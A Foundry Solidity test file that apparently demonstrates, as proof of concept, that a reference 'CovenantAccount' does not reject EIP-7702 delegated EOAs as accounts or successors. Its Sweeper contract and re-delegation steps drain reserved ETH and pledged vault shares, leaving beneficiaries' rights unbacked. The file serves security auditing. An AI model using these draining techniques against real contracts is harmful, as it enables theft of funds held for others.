// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {ERC1967Utils} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Utils.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {CovenantAccount} from "../src/CovenantAccount.sol";
import {IAccountCovenants} from "../src/IAccountCovenants.sol";
import {SuccessorConsents} from "../src/SuccessorConsents.sol";
import {Cash, Vault, CovenantAccountV2} from "./Mocks.sol";

/// Earlier delegate code that writes the ERC-1967 slot of the delegating EOA.
contract SlotWriter {
    function setImplementation(address implementation) external {
        bytes32 slot = ERC1967Utils.IMPLEMENTATION_SLOT;
        assembly ("memory-safe") {
            sstore(slot, implementation)
        }
    }
}

/// Code a key can delegate to later. Takes everything the account holds.
contract Sweeper {
    function sweep(IERC20 token, address payable to) external {
        if (address(token) != address(0)) token.transfer(to, token.balanceOf(address(this)));
        to.transfer(address(this).balance);
    }
}

/// The specification excludes "an EIP-7702 account whose original key can still send transactions or change the
/// delegation", and warns that an EIP-7702 delegated account is not a safe successor. The reference enforces
/// neither: it runs and claims support as the delegate of an EOA, and it migrates to a delegated EOA whose code can
/// change after the consent was checked. Both cases are visible on chain as a 23-byte 0xef0100 delegation indicator.
contract Delegation7702Test is Test {
    uint256 constant USD = 1e6;
    SuccessorConsents consents = new SuccessorConsents();
    CovenantAccount implementation = new CovenantAccount(consents);
    address bob = makeAddr("Bob, beneficiary");
    address payable taker = payable(makeAddr("Taker"));

    function setUp() public {
        vm.setEvmVersion("prague");
    }

    function _isDelegation(address account) internal view returns (bool) {
        return account.code.length == 23 && bytes3(account.code) == 0xef0100;
    }

    /// An EOA delegates to a slot writer, then to the reference account. The `guarded` check passes, the account
    /// claims support and grants a right, while the key can still move the reserved ETH.
    function _delegatedAccount() internal returns (address payable eoa, uint256 key) {
        (eoa, key) = makeAddrAndKeyPayable("Delegated EOA");
        vm.signAndAttachDelegation(address(new SlotWriter()), key);
        SlotWriter(eoa).setImplementation(address(implementation));
        vm.signAndAttachDelegation(address(implementation), key);
        CovenantAccount(eoa).initialize(eoa, 365 days);
        vm.deal(eoa, 1 ether);
        vm.prank(eoa);
        CovenantAccount(eoa)
            .openNativePayment(payable(bob), 1 ether, uint48(block.timestamp), uint48(block.timestamp + 30 days));
    }

    function makeAddrAndKeyPayable(string memory name) internal returns (address payable addr, uint256 key) {
        address a;
        (a, key) = makeAddrAndKey(name);
        addr = payable(a);
    }

    function test_7702_delegatedEoaClaimsSupportAndGrants() public {
        (address payable eoa,) = _delegatedAccount();
        CovenantAccount account = CovenantAccount(eoa);
        assertTrue(_isDelegation(eoa), "the account can see it is a delegated EOA");
        assertTrue(account.supportsInterface(type(IAccountCovenants).interfaceId), "claims support anyway");
        assertEq(account.openCovenants().length, 1);
        assertEq(account.reservedEth(), 1 ether);
        assertEq(account.exercisable(1), 1 ether);
        vm.prank(eoa);
        vm.expectRevert(CovenantAccount.Unbacked.selector);
        account.pay(taker, 1); // the account's own code keeps the reserve
    }

    function test_7702_keyRedelegatesAndTakesTheReserve() public {
        (address payable eoa, uint256 key) = _delegatedAccount();
        // A Type-4 authorization by the original key replaces the code. No consent, no migrate().
        vm.signAndAttachDelegation(address(new Sweeper()), key);
        Sweeper(eoa).sweep(IERC20(address(0)), taker);
        assertEq(taker.balance, 1 ether);
        assertEq(eoa.balance, 0);
        vm.prank(bob);
        vm.expectRevert();
        CovenantAccount(eoa).exercise(1, 1 ether);
    }

    function test_7702_keySendsReservedEthWithoutRunningCode() public {
        (address payable eoa,) = _delegatedAccount();
        // A plain transaction from the key moves value without executing the delegate.
        vm.prank(eoa, eoa);
        (bool ok,) = taker.call{value: 1 ether}("");
        assertTrue(ok);
        assertEq(eoa.balance, 0);
        assertEq(CovenantAccount(eoa).reservedEth(), 1 ether, "the right is still listed, now unbacked");
        vm.prank(bob);
        vm.expectRevert();
        CovenantAccount(eoa).exercise(1, 1 ether);
    }

    /// The beneficiary consents to a successor address that is a delegated EOA running reviewed code. The consent
    /// pins the code hash of the 23-byte indicator, which is checked only at migration. Afterwards the successor's
    /// key re-delegates, and the proxy runs the new code.
    function test_7702_delegatedSuccessorChangesCodeAfterMigration() public {
        Cash cash = new Cash();
        Vault vault = new Vault(cash);
        (address alice,) = makeAddrAndKey("Alice");
        CovenantAccount a = CovenantAccount(
            payable(new ERC1967Proxy(
                    address(implementation), abi.encodeCall(CovenantAccount.initialize, (alice, 365 days))
                ))
        );
        cash.mint(address(a), 1_000 * USD);
        vm.startPrank(alice);
        a.depositToVault(vault, 1_000 * USD);
        uint256 id = a.openVaultCollateral(
            bob, vault, 800 * USD, 600 * USD, uint48(block.timestamp), uint48(block.timestamp + 30 days)
        );
        vm.stopPrank();

        (address successor, uint256 successorKey) = makeAddrAndKey("Delegated successor");
        vm.signAndAttachDelegation(address(new CovenantAccountV2(consents)), successorKey);
        assertTrue(_isDelegation(successor));

        bytes32 right = a.rightKey(id);
        vm.prank(bob);
        consents.set(address(a), right, successor, true);
        assertTrue(a.acceptsSuccessor(successor));
        vm.prank(alice);
        a.migrate(successor);
        assertEq(CovenantAccountV2(payable(address(a))).version(), 2, "reviewed code runs at first");

        vm.signAndAttachDelegation(address(new Sweeper()), successorKey);
        assertFalse(consents.accepts(bob, address(a), right, successor), "consent no longer matches, never rechecked");
        Sweeper(address(a)).sweep(IERC20(address(vault)), taker);
        assertEq(vault.balanceOf(taker), 1_000 * USD, "pledged shares taken");
        assertEq(vault.balanceOf(address(a)), 0);
    }
}
